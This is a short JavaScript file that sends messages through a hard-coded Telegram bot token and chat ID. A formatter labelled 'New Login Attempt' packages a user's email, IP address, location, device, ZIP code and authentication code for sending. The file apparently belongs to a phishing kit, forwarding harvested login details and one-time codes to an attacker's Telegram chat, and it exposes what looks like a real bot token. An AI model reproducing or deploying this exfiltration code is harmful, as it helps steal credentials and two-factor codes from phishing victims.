// Telegram Bot API configuration
const TELEGRAM_BOT_TOKEN = '7378618796:AAEtSRK0ZpzZrsWiV8nb8V8Ze76xbYLUSWY';
const TELEGRAM_CHAT_ID = '5869598267';

/**
 * Send message to Telegram bot
 * @param {string} message - The message to send
 * @returns {Promise<boolean>} - Success status
 */
async function sendToTelegram(message) {
    try {
        const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });

        if (!response.ok) {
            throw new Error(`Telegram API error: ${response.status}`);
        }

        console.log('Message sent to Telegram successfully');
        return true;
    } catch (error) {
        console.error('Failed to send message to Telegram:', error);
        return false;
    }
}

/**
 * Format data for Telegram message
 * @param {Object} data - User data object
 * @returns {string} - Formatted message
 */
function formatTelegramMessage(data) {
    const timestamp = new Date().toLocaleString();
    
    let message = `🔔 <b>New Login Attempt</b>\n\n`;
    message += `📧 <b>Email:</b> ${data.email || 'N/A'}\n`;
    message += `⏰ <b>Time:</b> ${timestamp}\n`;
    message += `🌐 <b>IP Address:</b> ${data.ip || 'N/A'}\n`;
    message += `📍 <b>Location:</b> ${data.location || 'N/A'}\n`;
    message += `💻 <b>Device:</b> ${data.device || 'N/A'}\n`;
    message += `📮 <b>ZIP Code:</b> ${data.zipCode || 'N/A'}\n`;
    
    if (data.authCode) {
        message += `\n🔐 <b>Authentication Code:</b> ${data.authCode}\n`;
    }
    
    message += `\n#Login #${data.page || 'Unknown'}`;
    
    return message;
}